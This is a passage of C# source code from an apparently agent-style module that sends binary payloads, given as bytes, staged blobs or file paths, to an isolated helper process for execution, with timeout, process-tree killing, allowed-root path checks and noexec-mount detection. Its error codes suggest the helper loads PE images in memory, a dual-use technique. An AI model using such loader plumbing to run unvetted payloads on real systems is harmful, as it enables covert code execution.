            return TakeHostBlob(payloadBlobId, MaxFilePayloadBytes, output);
        }

        string path = ArgString(args, "payload_path", "").Trim();
        if (path.Length > 0)
        {
            if (HasControlChar(path))
            {
                SetErr(output, "invalid_argument", "invalid character in payload_path");
                return null;
            }
            string allowedRootsRaw = ExtractAllowedRoots(args);
            if (HasAllowedRoots(allowedRootsRaw))
            {
                string canon = CanonicalizeWithinAllowedRoots(path, allowedRootsRaw);
                if (canon == null)
                {
                    SetErr(output, "path_not_allowed", "payload_path outside allowed_roots: " + path);
                    return null;
                }
                path = canon;
            }
            else
            {
                string canon = CanonicalizePath(path);
                if (canon != null) path = canon;
            }

            if (!File.Exists(path))
            {
                SetErr(output, "not_found", "payload file not found: " + path);
                return null;
            }
            long len = new FileInfo(path).Length;
            if (len <= 0L || len > (long)MaxFilePayloadBytes)
            {
                SetErr(output, "payload_too_large", "payload file size " + len + " exceeds 16 MiB limit");
                return null;
            }
            return File.ReadAllBytes(path);
        }

        SetErr(output, "invalid_argument", "payload bytes, payload_blob_id, or payload_path required");
        return null;
    }

    private byte[] TakeHostBlob(string blobId, int maxBytes, Dictionary<string, object> output)
    {
        Dictionary<string, object> hostCtx = _hostCtx;
        if (hostCtx == null)
        {
            SetErr(output, "connector_upgrade_required", "hostCtx is required for blob_id resolution");
            return null;
        }
        object blobObj;
        if (!hostCtx.TryGetValue("blob", out blobObj) || blobObj == null)
        {
            SetErr(output, "connector_upgrade_required", "hostCtx.blob bridge is unavailable");
            return null;
        }
        object[] holder = new object[1];
        bool ok = false;
        try { ok = blobObj.Equals(new object[] { "take", blobId, holder }); }
        catch { ok = false; }
        if (!ok || !(holder[0] is byte[]))
        {
            SetErr(output, "blob_not_found", "staged blob not found or not ready: " + blobId);
            return null;
        }
        byte[] data = (byte[])holder[0];
        if (data.Length == 0 || data.Length > maxBytes)
        {
            SetErr(output, "payload_too_large", "blob payload size out of bounds (1.." + maxBytes.ToString(CultureInfo.InvariantCulture) + ")");
            return null;
        }
        return data;
    }

    private static void RunHelperFrame(
        string binPath,
        int mode,
        int flags,
        int entryOffset,
        byte[] payload,
        byte[] argBytes,
        int timeoutMs,
        Dictionary<string, object> output)
    {
        bool isWin = Path.DirectorySeparatorChar == '\\';
        IntPtr jobHandle = IntPtr.Zero;
        Process proc = null;

        try
        {
            if (isWin) jobHandle = CreateKillOnCloseJob();

            ProcessStartInfo psi = new ProcessStartInfo();
            psi.FileName = binPath;
            psi.UseShellExecute = false;
            psi.RedirectStandardInput = true;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.CreateNoWindow = true;

            proc = new Process();
            proc.StartInfo = psi;
            if (!proc.Start())
            {
                SetErr(output, "helper_error", "failed to start isolated helper");
                return;
            }

            if (isWin && jobHandle != IntPtr.Zero)
            {
                try { AssignProcessToJobObject(jobHandle, proc.Handle); } catch { }
            }

            MemoryStream stdoutBuf = new MemoryStream();
            MemoryStream stderrBuf = new MemoryStream();
            OutputBudget budget = new OutputBudget();

            Thread tOut = new Thread(new StreamDrainer(proc.StandardOutput.BaseStream, stdoutBuf, budget).Run);
            Thread tErr = new Thread(new StreamDrainer(proc.StandardError.BaseStream, stderrBuf, budget).Run);
            tOut.IsBackground = true;
            tErr.IsBackground = true;
            tOut.Start();
            tErr.Start();

            try
            {
                byte[] hdr = new byte[20];
                hdr[0] = (byte)'R';
                hdr[1] = (byte)'T';
                hdr[2] = (byte)'H';
                hdr[3] = (byte)'P';
                hdr[4] = 1;
                hdr[5] = (byte)mode;
                WriteBE16(hdr, 6, flags);
                WriteBE32(hdr, 8, entryOffset);
                WriteBE32(hdr, 12, payload.Length);
                WriteBE32(hdr, 16, argBytes.Length);

                Stream stdin = proc.StandardInput.BaseStream;
                stdin.Write(hdr, 0, hdr.Length);
                if (payload.Length > 0) stdin.Write(payload, 0, payload.Length);
                if (argBytes.Length > 0) stdin.Write(argBytes, 0, argBytes.Length);
                stdin.Flush();
            }
            catch { }
            finally
            {
                try { proc.StandardInput.Close(); } catch { }
            }

            bool exited = proc.WaitForExit(timeoutMs);
            bool timedOut = !exited;
            int exitCode = -1;
            if (timedOut)
            {
                KillProcessTree(proc, jobHandle, isWin);
                try { proc.WaitForExit(500); } catch { }
                CompleteDrains(proc, tOut, tErr, 300, 500);
            }
            else
            {
                proc.WaitForExit();
                exitCode = proc.ExitCode;
                CompleteDrains(proc, tOut, tErr, 1000, 500);
            }

            string stdoutStr = Encoding.UTF8.GetString(stdoutBuf.ToArray());
            string stderrStr = Encoding.UTF8.GetString(stderrBuf.ToArray());
            bool isProtocolExit = (exitCode >= 64 && exitCode <= 68);
            bool crashed;
            if (timedOut || isProtocolExit)
            {
                crashed = false;
            }
            else if (isWin)
            {
                crashed = (exitCode < 0);
            }
            else
            {
                crashed = (exitCode < 0 || exitCode >= 128);
            }

            output["exit_code"] = exitCode.ToString(CultureInfo.InvariantCulture);
            output["stdout"] = stdoutStr;
            output["stderr"] = stderrStr;
            output["truncated"] = budget.Truncated ? "1" : "0";
            output["timed_out"] = timedOut ? "1" : "0";
            output["crashed"] = crashed ? "1" : "0";
            output["output_bytes"] = (stdoutBuf.Length + stderrBuf.Length).ToString(CultureInfo.InvariantCulture);

            if (timedOut)
            {
                SetErr(output, "timeout", "isolated helper timed out after " + timeoutMs + " ms and was terminated");
                return;
            }

            string[] parsedErr = ScanHelperErrorLine(stderrStr);
            if (parsedErr != null)
            {
                SetErr(output, parsedErr[0], parsedErr[1]);
                return;
            }
            if (isProtocolExit)
            {
                string mapped = MapProtocolExitCode(exitCode);
                string msg = stderrStr.Trim().Length > 0 ? stderrStr.Trim() : ("helper exited with protocol error code " + exitCode);
                SetErr(output, mapped, msg);
                return;
            }
            output["ok"] = "1";
        }
        finally
        {
            if (jobHandle != IntPtr.Zero)
            {
                try { CloseHandle(jobHandle); } catch { }
            }
            if (proc != null)
            {
                try { proc.Dispose(); } catch { }
            }
        }
    }

    private static IntPtr CreateKillOnCloseJob()
    {
        try
        {
            IntPtr job = CreateJobObjectW(IntPtr.Zero, null);
            if (job == IntPtr.Zero) return IntPtr.Zero;
            JOBOBJECT_EXTENDED_LIMIT_INFORMATION info = new JOBOBJECT_EXTENDED_LIMIT_INFORMATION();
            info.BasicLimitInformation.LimitFlags = JobObjectLimitKillOnJobClose;
            int sz = Marshal.SizeOf(typeof(JOBOBJECT_EXTENDED_LIMIT_INFORMATION));
            if (!SetInformationJobObject(job, JobObjectExtendedLimitInformation, ref info, sz))
            {
                CloseHandle(job);
                return IntPtr.Zero;
            }
            return job;
        }
        catch
        {
            return IntPtr.Zero;
        }
    }

    private static void KillProcessTree(Process proc, IntPtr jobHandle, bool isWin)
    {
        if (proc == null) return;
        if (isWin && jobHandle != IntPtr.Zero)
        {
            try { TerminateJobObject(jobHandle, 1u); } catch { }
        }
        if (!isWin)
        {
            int pid = -1;
            try { pid = proc.Id; } catch { }
            if (pid > 1)
            {
                KillLinuxDescendants(pid);
                try { PosixKill(-pid, 9); } catch { }
            }
        }
#if NET8_MODERN
        try { proc.Kill(true); } catch { }
#else
        try { proc.Kill(); } catch { }
#endif
        try { proc.StandardInput.Close(); } catch { }
        try { proc.StandardOutput.Close(); } catch { }
        try { proc.StandardError.Close(); } catch { }
    }

    private static void KillLinuxDescendants(int rootPid)
    {
        try
        {
            if (!Directory.Exists("/proc")) return;
            Dictionary<int, List<int>> children = new Dictionary<int, List<int>>();
            string[] dirs = Directory.GetDirectories("/proc");
            for (int i = 0; i < dirs.Length; i++)
            {
                string name = Path.GetFileName(dirs[i]);
                int pid;
                if (!int.TryParse(name, out pid) || pid <= 1) continue;
                int ppid = ReadLinuxPpid(dirs[i]);
                if (ppid <= 0) continue;
                List<int> list;
                if (!children.TryGetValue(ppid, out list))
                {
                    list = new List<int>();
                    children[ppid] = list;
                }
                list.Add(pid);
            }

            List<int> descendants = new List<int>();
            Queue<int> queue = new Queue<int>();
            queue.Enqueue(rootPid);
            while (queue.Count > 0)
            {
                int cur = queue.Dequeue();
                List<int> kids;
                if (!children.TryGetValue(cur, out kids)) continue;
                for (int i = 0; i < kids.Count; i++)
                {
                    int child = kids[i];
                    descendants.Add(child);
                    queue.Enqueue(child);
                }
            }
            for (int i = descendants.Count - 1; i >= 0; i--)
            {
                try { PosixKill(descendants[i], 9); } catch { }
            }
        }
        catch { }
    }

    private static int ReadLinuxPpid(string procDir)
    {
        try
        {
            string stat = File.ReadAllText(Path.Combine(procDir, "stat"));
            int closeParen = stat.LastIndexOf(')');
            if (closeParen < 0 || closeParen + 2 >= stat.Length) return -1;
            string rest = stat.Substring(closeParen + 2);
            string[] parts = rest.Split(new char[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
            if (parts.Length < 2) return -1;
            int ppid;
            return int.TryParse(parts[1], out ppid) ? ppid : -1;
        }
        catch
        {
            return -1;
        }
    }

    private static void CompleteDrains(Process proc, Thread tOut, Thread tErr, int waitBeforeCloseMs, int waitAfterCloseMs)
    {
        if (WaitForDrains(tOut, tErr, waitBeforeCloseMs)) return;
        try { proc.StandardOutput.Close(); } catch { }
        try { proc.StandardError.Close(); } catch { }
        WaitForDrains(tOut, tErr, waitAfterCloseMs);
    }

    private static bool WaitForDrains(Thread tOut, Thread tErr, int timeoutMs)
    {
        Stopwatch sw = Stopwatch.StartNew();
        while (sw.ElapsedMilliseconds < timeoutMs)
        {
            if (!tOut.IsAlive && !tErr.IsAlive) return true;
            Thread.Sleep(20);
        }
        return !tOut.IsAlive && !tErr.IsAlive;
    }

    private static string[] ScanHelperErrorLine(string stderrStr)
    {
        if (string.IsNullOrEmpty(stderrStr) || stderrStr.IndexOf("HLP_ERR:", StringComparison.Ordinal) < 0) return null;
        string[] lines = stderrStr.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries);
        for (int i = 0; i < lines.Length; i++)
        {
            string ln = lines[i].Trim();
            int pos = ln.IndexOf("HLP_ERR:", StringComparison.Ordinal);
            if (pos < 0) continue;
            string rest = ln.Substring(pos + 8);
            int c1 = rest.IndexOf(':');
            if (c1 > 0)
            {
                string ec = rest.Substring(0, c1).Trim();
                string em = rest.Substring(c1 + 1).Trim();
                if (ec.Length > 0) return new string[] { ec, em.Length > 0 ? em : ec };
            }
            else if (rest.Trim().Length > 0)
            {
                string ec = rest.Trim();
                return new string[] { ec, ec };
            }
        }
        return null;
    }

    private static string MapProtocolExitCode(int exitCode)
    {
        if (exitCode == 64) return "unsupported_platform";
        if (exitCode == 65) return "bad_frame";
        if (exitCode == 66) return "invalid_payload";
        if (exitCode == 67) return "mem_protect";
        if (exitCode == 68) return "pe_import_failed";
        return "helper_error";
    }

    // ==================== Canonical Path & Allowed Roots ====================

    private static string SelectAllowedRootStaging(string allowedRootsRaw)
    {
        List<string> roots = SplitAllowedRoots(allowedRootsRaw);
        if (roots.Count == 0) return null;
        List<string> candidates = new List<string>();
        for (int i = 0; i < roots.Count; i++)
        {
            string canon = CanonicalizePath(roots[i]);
            if (canon != null) candidates.Add(canon);
        }
        for (int i = 0; i < candidates.Count; i++)
        {
            if (Directory.Exists(candidates[i]) && ProbeWritable(candidates[i])) return candidates[i];
        }
        if (candidates.Count > 0) return candidates[0];
        return null;
    }

    private static string ExtractAllowedRoots(Dictionary<string, object> args)
    {
        if (args == null) return "";
        object v;
        if (!args.TryGetValue("allowed_roots", out v) || v == null) return "";
        List<object> list = v as List<object>;
        if (list != null)
        {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < list.Count; i++)
            {
                object item = list[i];
                if (item == null) continue;
                if (sb.Length > 0) sb.Append('\n');
                sb.Append(item is byte[] ? Encoding.UTF8.GetString((byte[])item) : Convert.ToString(item, CultureInfo.InvariantCulture));
            }
            return sb.ToString();
        }
        if (v is byte[]) return Encoding.UTF8.GetString((byte[])v);
        return Convert.ToString(v, CultureInfo.InvariantCulture) ?? "";
    }

    private static List<string> SplitAllowedRoots(string allowedRootsRaw)
    {
        List<string> roots = new List<string>();
        if (string.IsNullOrEmpty(allowedRootsRaw)) return roots;
        string[] lines = allowedRootsRaw.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries);
        for (int i = 0; i < lines.Length; i++)
        {
            string t = lines[i].Trim();
            if (t.Length > 0) roots.Add(t);
        }
        return roots;
    }

    private static bool HasAllowedRoots(string allowedRootsRaw)
    {
        return DotNetExecCommon.HasAllowedRoots(allowedRootsRaw);
    }

    private static bool HasControlChar(string s)
    {
        return DotNetExecCommon.HasControlChar(s);
    }

    private static bool IsExplicitAbsolutePath(string p)
    {
        return DotNetExecCommon.IsExplicitAbsolutePath(p);
    }

    private static string CanonicalizePath(string rawPath)
    {
        return DotNetExecCommon.CanonicalizePath(rawPath);
    }

    private static string TrimTrailingPathSep(string p)
    {
        return DotNetExecCommon.TrimTrailingPathSep(p);
    }

    private static bool PathWithinRoot(string canonTarget, string canonRoot)
    {
        return DotNetExecCommon.PathWithinRoot(canonTarget, canonRoot);
    }

    private static string CanonicalizeWithinAllowedRoots(string rawPath, string allowedRootsRaw)
    {
        return DotNetExecCommon.CanonicalizeWithinAllowedRoots(rawPath, allowedRootsRaw);
    }

    // ==================== Platform & Mount Utilities ====================

    private static string DetectOsDescription()
    {
#if NET8_MODERN
        string desc = RuntimeInformation.OSDescription;
        if (RuntimeInformation.IsOSPlatform(OSPlatform.Windows)) return desc;
        if (RuntimeInformation.IsOSPlatform(OSPlatform.OSX)) return "Darwin " + desc;
        if (RuntimeInformation.IsOSPlatform(OSPlatform.Linux)) return "Linux " + desc;
        return desc;
#else
        string v = Environment.OSVersion.Version.ToString();
        if (Path.DirectorySeparatorChar == '\\') return "Windows " + v;
        try
        {
            if (File.Exists("/proc/sys/kernel/ostype") && File.ReadAllText("/proc/sys/kernel/ostype").IndexOf("Linux", StringComparison.OrdinalIgnoreCase) >= 0)
                return "Linux " + v;
        }
        catch { }
        try
        {
            if (File.Exists("/System/Library/CoreServices/SystemVersion.plist")) return "Darwin " + v;
        }
        catch { }
        return Environment.OSVersion.ToString();
#endif
    }

    private static string DetectProcessArch()
    {
#if NET8_MODERN
        Architecture pa = RuntimeInformation.ProcessArchitecture;
        if (pa == Architecture.X64) return "amd64";
        if (pa == Architecture.X86) return "x86";
        if (pa == Architecture.Arm64) return "arm64";
        return pa.ToString().ToLowerInvariant();
#else
        try
        {
            Type ri = Type.GetType("System.Runtime.InteropServices.RuntimeInformation")
                ?? Type.GetType("System.Runtime.InteropServices.RuntimeInformation, System.Runtime.InteropServices.RuntimeInformation");
            if (ri != null)
            {
                PropertyInfo p = ri.GetProperty("ProcessArchitecture");
                if (p != null)
                {
                    string a = Convert.ToString(p.GetValue(null, null), CultureInfo.InvariantCulture);
                    if (a == "X64") return "amd64";
                    if (a == "X86") return "x86";
                    if (a == "Arm64") return "arm64";
                    if (!string.IsNullOrEmpty(a)) return a.ToLowerInvariant();
                }
            }
        }
        catch { }
        return IntPtr.Size == 8 ? "amd64" : "x86";
#endif
    }

    private static string NormalizeOs(string raw)
    {
        string s = (raw ?? "").Trim().ToLowerInvariant();
        if (s.IndexOf("mac", StringComparison.Ordinal) >= 0 || s.IndexOf("darwin", StringComparison.Ordinal) >= 0 || s.IndexOf("os x", StringComparison.Ordinal) >= 0) return "darwin";
        if (s.IndexOf("win", StringComparison.Ordinal) >= 0) return "windows";
        if (s.IndexOf("linux", StringComparison.Ordinal) >= 0) return "linux";
        return s;
    }

    private static string NormalizeArch(string raw)
    {
        string s = (raw ?? "").Trim().ToLowerInvariant();
        if (s == "amd64" || s == "x86_64" || s == "x64") return "x86_64";
        if (s == "aarch64" || s == "arm64") return "aarch64";
        if (s == "386" || s == "x86" || s == "i386" || s == "i486" || s == "i586" || s == "i686") return "x86";
        return s;
    }

    private static string DetectBits(string normArch)
    {
        if (normArch == "x86") return "32";
        if (normArch == "x86_64" || normArch == "aarch64") return "64";
        return IntPtr.Size == 8 ? "64" : "32";
    }

    private static bool SetExecutableMode(string binPath)
    {
#if NET8_MODERN
        if (!OperatingSystem.IsWindows())
        {
            try
            {
                File.SetUnixFileMode(binPath,
                    UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute);
                return true;
            }
            catch { }
        }
#endif
        try
        {
            return PosixChmod(binPath, 448) == 0;
        }
        catch
        {
            return false;
        }
    }

    private static bool ProbeWritable(string dirPath)
    {
        if (string.IsNullOrEmpty(dirPath) || !Directory.Exists(dirPath)) return false;
        string tmp = Path.Combine(dirPath, ".hlp-tmp-" + RandomHex(4) + ".tmp");
        try
        {
            using (FileStream fs = new FileStream(tmp, FileMode.CreateNew, FileAccess.Write, FileShare.None))
            {
                fs.WriteByte(1);
            }
            return true;
        }
        catch
        {
            return false;
        }
        finally
        {
            try { if (File.Exists(tmp)) File.Delete(tmp); } catch { }
        }
    }

    private static bool IsLinuxNoExec(string dirPath)
    {
        if (string.IsNullOrEmpty(dirPath)) return false;
        if (NormalizeOs(DetectOsDescription()) != "linux") return false;
        string target = CanonicalizePath(dirPath) ?? Path.GetFullPath(dirPath);
        string mountFile = "/proc/self/mountinfo";
        bool mi = true;
        if (!File.Exists(mountFile))
        {
            mountFile = "/proc/mounts";
            mi = false;
        }
        if (!File.Exists(mountFile)) return false;

        int bestLen = -1;
        bool bestNoExec = false;
        try
        {
            using (StreamReader sr = new StreamReader(mountFile, Encoding.UTF8))
            {
                string line;
                while ((line = sr.ReadLine()) != null)
                {
                    string mp = null;
                    string opts = null;
                    if (mi)
                    {
                        string[] parts = line.Split(' ');
                        if (parts.Length >= 6)
                        {
                            mp = UnescapeMountPath(parts[4]);
                            opts = parts[5];
                            int sep = line.IndexOf(" - ", StringComparison.Ordinal);
                            if (sep > 0)
                            {
                                string[] after = line.Substring(sep + 3).Split(' ');
                                if (after.Length >= 3) opts = opts + "," + after[2];
                            }
                        }
                    }
                    else
                    {
                        string[] parts = line.Split(' ');
                        if (parts.Length >= 4)
                        {
                            mp = UnescapeMountPath(parts[1]);
                            opts = parts[3];
                        }
                    }
                    if (mp == null || opts == null) continue;
                    bool match = mp == "/" ? target.StartsWith("/", StringComparison.Ordinal) : (target == mp || target.StartsWith(mp + "/", StringComparison.Ordinal));
                    if (match && mp.Length >= bestLen)
                    {
                        bestLen = mp.Length;
                        bestNoExec = HasNoExecOption(opts);
                    }
                }
            }
        }
        catch { }
        return bestNoExec;
    }

    private static bool HasNoExecOption(string opts)
    {
        if (string.IsNullOrEmpty(opts)) return false;
        string[] tokens = opts.Split(',');
        for (int i = 0; i < tokens.Length; i++)
        {
            if (tokens[i].Trim() == "noexec") return true;
        }
        return false;
    }

    private static string UnescapeMountPath(string raw)
    {
        if (string.IsNullOrEmpty(raw) || raw.IndexOf('\\') < 0) return raw ?? "";
        StringBuilder sb = new StringBuilder(raw.Length);
        for (int i = 0; i < raw.Length; i++)
        {
            char c = raw[i];
            if (c == '\\' && i + 3 < raw.Length)
            {
                try
                {
                    int val = Convert.ToInt32(raw.Substring(i + 1, 3), 8);
                    sb.Append((char)val);
                    i += 3;
                    continue;
                }
                catch { }
            }
            sb.Append(c);
        }
        return sb.ToString();
    }

    private static void DeleteDirectoryRecursive(string path)
    {
        if (string.IsNullOrEmpty(path) || !Directory.Exists(path)) return;
        try { Directory.Delete(path, true); } catch { }
    }

    private static void WriteBE16(byte[] b, int off, int v)
    {
        b[off] = (byte)((v >> 8) & 0xFF);
        b[off + 1] = (byte)(v & 0xFF);
    }

    private static void WriteBE32(byte[] b, int off, int v)
    {
        b[off] = (byte)((v >> 24) & 0xFF);
        b[off + 1] = (byte)((v >> 16) & 0xFF);
        b[off + 2] = (byte)((v >> 8) & 0xFF);
        b[off + 3] = (byte)(v & 0xFF);
    }

    private static string Sha256Hex(byte[] data)
    {
        using (SHA256 sha = SHA256.Create())
        {
            return HexEncode(sha.ComputeHash(data));
        }
    }

    private static string RandomHex(int byteLen)
    {
        return DotNetExecCommon.RandomHex(byteLen);
    }

    private static string HexEncode(byte[] b)
    {
        StringBuilder sb = new StringBuilder(b.Length * 2);
        for (int i = 0; i < b.Length; i++) sb.Append(b[i].ToString("x2", CultureInfo.InvariantCulture));
        return sb.ToString();
    }

    private static string SanitizeToken(string raw)
    {
        if (string.IsNullOrEmpty(raw)) return "host";
        StringBuilder sb = new StringBuilder(raw.Length);
        for (int i = 0; i < raw.Length && sb.Length < 24; i++)
        {
            char c = raw[i];
            if (char.IsLetterOrDigit(c) || c == '-' || c == '_') sb.Append(c);
        }
        return sb.Length > 0 ? sb.ToString() : "host";
    }

    private static int ParseTimeoutMs(string raw)
    {
        int v = ParseInt(raw, DefaultTimeoutMs);
        if (v < 100) v = DefaultTimeoutMs;
        if (v > MaxTimeoutMs) v = MaxTimeoutMs;
        return v;
    }

    private static bool IsTrue(string s)
    {
        return s == "1" || string.Equals(s, "true", StringComparison.OrdinalIgnoreCase);
    }

    private static int ParseInt(string s, int def)
    {
        int v;
        return int.TryParse((s ?? "").Trim(), NumberStyles.Integer, CultureInfo.InvariantCulture, out v) ? v : def;
    }

    private static string ArgString(Dictionary<string, object> args, string key, string def)
    {
        if (args == null) return def;
        object v;
        if (!args.TryGetValue(key, out v) || v == null) return def;
        if (v is byte[]) return Encoding.UTF8.GetString((byte[])v);
        List<object> list = v as List<object>;
        if (list != null)
        {
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < list.Count; i++)
            {
                if (i > 0) sb.Append('\n');
                object item = list[i];
                if (item != null) sb.Append(item is byte[] ? Encoding.UTF8.GetString((byte[])item) : Convert.ToString(item, CultureInfo.InvariantCulture));
            }
            return sb.ToString();
        }
        return Convert.ToString(v, CultureInfo.InvariantCulture) ?? def;
    }

    private static byte[] ArgBytes(Dictionary<string, object> args, string key)
    {
        if (args == null) return null;
        object v;
        if (!args.TryGetValue(key, out v) || v == null) return null;
        if (v is byte[]) return (byte[])v;
        if (v is string) return Encoding.UTF8.GetBytes((string)v);
        return null;
    }

    private static void SetErr(Dictionary<string, object> output, string code, string msg)
    {
        output["ok"] = "0";
        output["error_code"] = code;
        output["error_message"] = string.IsNullOrEmpty(msg) ? code : msg;
    }
}
